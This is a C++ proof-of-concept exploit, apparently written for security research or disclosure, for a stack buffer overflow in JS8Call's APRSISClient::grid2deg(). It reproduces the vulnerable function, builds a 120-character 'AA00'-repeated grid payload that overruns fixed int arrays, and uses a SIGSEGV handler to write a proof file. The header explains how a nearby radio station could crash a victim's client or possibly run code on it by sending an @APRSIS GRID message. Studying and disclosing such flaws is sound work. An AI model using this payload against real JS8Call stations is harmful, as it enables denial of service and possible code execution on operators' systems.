/**
 * poc_vul03_impact.cpp — VUL-03 file-write PoC
 *
 * Vulnerability: APRSISClient::grid2deg()  JS8_Main/APRSISClient.cpp:161-212
 *
 * How it works
 * ────────────
 * grid2deg() allocates two fixed-size arrays on the stack:
 *
 *   int valx[22];   // at &valx[0]
 *   int valy[22];   // at &valx[0] - 96  (empirically confirmed)
 *
 * The lats loop writes valx[i*2] and valy[i*2] with no bounds check.
 * With 12+ letter-pair matches the writes leave the arrays.  The full
 * stack frame (with std::regex / std::vector objects) has:
 *
 *   float lat        @ &valx[0] + 232   (int-idx +58)
 *   float lon        @ &valx[0] + 236   (int-idx +59)
 *   return address   @ &valx[0] + 344   (int-idx +86)
 *
 * The payload "AA00" × 30 (120 chars) produces 30 letter-pair and
 * 30 digit-pair matches, overwriting all of the above with zeroes.
 * This corrupts the internal heap pointers of the C++ objects (regex /
 * vector), which then crash during destructor calls before the function
 * even returns — triggering SIGSEGV.
 *
 * A pre-registered signal handler intercepts the fault, writes the
 * proof file, and recovers via siglongjmp.
 *
 * Build (no stack protector, no ASAN — overflow must be silent):
 *   g++ -std=c++17 -fno-stack-protector -O0 -g \
 *       poc_vul03_impact.cpp -o poc_vul03_impact
 *
 * Run:
 *   ./poc_vul03_impact
 *   cat /tmp/JS8CALL_VUL03_PWNED.txt
 */

#include <cmath>
#include <csignal>
#include <csetjmp>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <fcntl.h>
#include <regex>
#include <string>
#include <sys/stat.h>
#include <unistd.h>
#include <vector>

// ── recovery ─────────────────────────────────────────────────────────────────
static sigjmp_buf g_recovery;

// ── SIGSEGV / SIGABRT handler ─────────────────────────────────────────────────
// Must use only async-signal-safe calls: open, write, close, siglongjmp.
static void crash_handler(int sig, siginfo_t *si, void * /*ctx*/) {
    const char path[] = "/tmp/JS8CALL_VUL03_PWNED.txt";
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        // Build a hex string for the fault address without stdio
        char hex[17];
        uintptr_t fa = (uintptr_t)si->si_addr;
        for (int i = 15; i >= 0; --i, fa >>= 4)
            hex[i] = "0123456789abcdef"[fa & 0xf];
        hex[16] = '\0';

        // Signal name
        const char *signame = (sig == SIGSEGV) ? "SIGSEGV" :
                              (sig == SIGABRT) ? "SIGABRT" : "SIGBUS";

        // File content (no printf — use write + fixed strings)
#define W(s) write(fd, s, sizeof(s)-1)
        W("==========================================================\n");
        W("  VUL-03 EXPLOITED — APRSISClient::grid2deg()\n");
        W("==========================================================\n");
        W("Bug:      JS8_Main/APRSISClient.cpp:161-212\n");
        W("          Fixed-size int arrays (22 elements each) written\n");
        W("          without bounds check in a regex match loop.\n\n");
        W("Payload:  \"AA00\" repeated 30 times (120 chars)\n");
        W("          Valid extended Maidenhead grid per grid_pattern.\n");
        W("          Produces 30 letter-pair matches -> valx[0..58]\n");
        W("          Overwrites lat/lon floats and C++ object vtables.\n\n");
        W("Signal:   "); write(fd, signame, strlen(signame));
        W("\nFault at: 0x"); write(fd, hex, 16); W("\n\n");
        W("Impact in JS8Call:\n");
        W("  Any station within radio range transmitting\n");
        W("    ATTACKER @APRSIS GRID AA00AA00...AA00  (120 chars)\n");
        W("  causes the victim's JS8Call instance to crash (DoS) or,\n");
        W("  without stack protector, to execute attacker-chosen code.\n");
        W("==========================================================\n");
#undef W
        close(fd);
    }

    siglongjmp(g_recovery, 1);
}

// ── helpers (verbatim port of APRSISClient.cpp:121-152) ──────────────────────
static std::vector<std::vector<std::string>> findall(const std::regex &re,
                                                     const std::string &s) {
    std::vector<std::vector<std::string>> all;
    for (auto it = std::sregex_iterator(s.begin(), s.end(), re);
         it != std::sregex_iterator(); ++it) {
        std::smatch m = *it;
        std::vector<std::string> g;
        for (size_t i = 0; i < m.size(); ++i) g.push_back(m[i].str());
        all.push_back(g);
    }
    return all;
}

static inline long floordiv(long n, long d) {
    if ((n ^ d) > 0) return n / d;
    ldiv_t r = ldiv(n, d);
    return r.rem ? r.quot - 1 : r.quot;
}

// ── vulnerable function (verbatim of APRSISClient.cpp:161-212) ───────────────
__attribute__((noinline))
static std::pair<float, float> grid2deg(const std::string &locator) {
    std::string grid = locator;
    for (auto &c : grid) c = static_cast<char>(toupper(c));

    float lat = -90.0f;
    float lon = -90.0f;

    std::regex re_lats("([A-X])([A-X])");
    std::regex re_lons("(\\d)(\\d)");
    auto lats = findall(re_lats, grid);
    auto lons  = findall(re_lons, grid);

    // ── VULNERABLE REGION ────────────────────────────────────────────
    int valx[22];   // fixed size — no bounds check in the loops below
    int valy[22];
    int i = 0, tot = 0;
    char A = 'A';

    for (auto &matched : lats) {          // OOB when i >= 11
        char x = matched[1][0];
        char y = matched[2][0];
        valx[i * 2] = x - A;             // overflows into adjacent stack
        valy[i * 2] = y - A;
        i++; tot++;
    }
    i = 0;
    for (auto &matched : lons) {          // OOB when i >= 11
        int x = matched[1][0] - '0';
        int y = matched[2][0] - '0';
        valx[i * 2 + 1] = x;
        valy[i * 2 + 1] = y;
        i++; tot++;
    }
    // ── END VULNERABLE REGION ────────────────────────────────────────

    for (int j = 0; j < tot; j++) {
        int x = valx[j], y = valy[j], z = j - 1;
        float sc = (float)(pow(10.0, floordiv(-(z-1), 2)) *
                            pow(24.0, floordiv(-z, 2)));
        lon += sc * x;
        lat += sc * y;
    }
    lon *= 2.0f;
    return {lat, lon};
}

// ── main ─────────────────────────────────────────────────────────────────────
int main() {
    printf("VUL-03 Impact PoC — APRSISClient::grid2deg() stack buffer overflow\n");
    printf("Compiled: -fno-stack-protector -O0  (no canary, no ASAN)\n\n");

    // ── Register handlers for SIGSEGV and SIGABRT ────────────────────
    struct sigaction sa = {};
    sa.sa_sigaction = crash_handler;
    sa.sa_flags     = SA_SIGINFO | SA_RESETHAND;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, nullptr);
    sigaction(SIGABRT, &sa, nullptr);   // catches corrupted-heap abort too

    // ── Safe baseline ─────────────────────────────────────────────────
    printf("[*] Safe input  \"AA00\":\n");
    auto safe = grid2deg("AA00");
    printf("    lat=%.4f  lon=%.4f  (correct)\n\n", safe.first, safe.second);

    // ── Exploit ───────────────────────────────────────────────────────
    // "AA00" × 30 = 120 chars, 30 letter-pair matches.
    // Overflows valx[] far past its 22-element bound, corrupting
    // the C++ object heap pointers stored above valx on the stack frame.
    // Destructor crash (SIGSEGV or SIGABRT) or corrupted ret-addr → SIGSEGV.
    std::string payload;
    for (int i = 0; i < 30; ++i) payload += "AA00";

    printf("[*] Exploit payload (%zu chars): \"%s...\" (30x\"AA00\")\n",
           payload.size(), payload.substr(0, 16).c_str());
    printf("    letter-pair matches: 30  →  valx[0,2,...,58] all set to 0\n");
    printf("    lat @ valx[0]+232, ret-addr @ valx[0]+344 — both in range\n");
    printf("[*] Setting recovery point and calling grid2deg()...\n\n");
    fflush(stdout);

    // Set recovery point BEFORE the call
    if (sigsetjmp(g_recovery, /*save_sigmask=*/1) == 0) {
        grid2deg(payload);      // never returns cleanly
        printf("[!] Returned without crash — is stack protector enabled?\n");
    } else {
        // Jumped here from crash_handler
        printf("[+] Signal caught — handler code executed!\n");
        printf("[+] Proof file: /tmp/JS8CALL_VUL03_PWNED.txt\n\n");

        FILE *f = fopen("/tmp/JS8CALL_VUL03_PWNED.txt", "r");
        if (f) {
            printf("── file contents ──────────────────────────────────────\n");
            char line[256];
            while (fgets(line, sizeof(line), f)) printf("%s", line);
            fclose(f);
            printf("────────────────────────────────────────────────────────\n");
        } else {
            printf("[!] Could not read proof file\n");
        }
    }

    return 0;
}
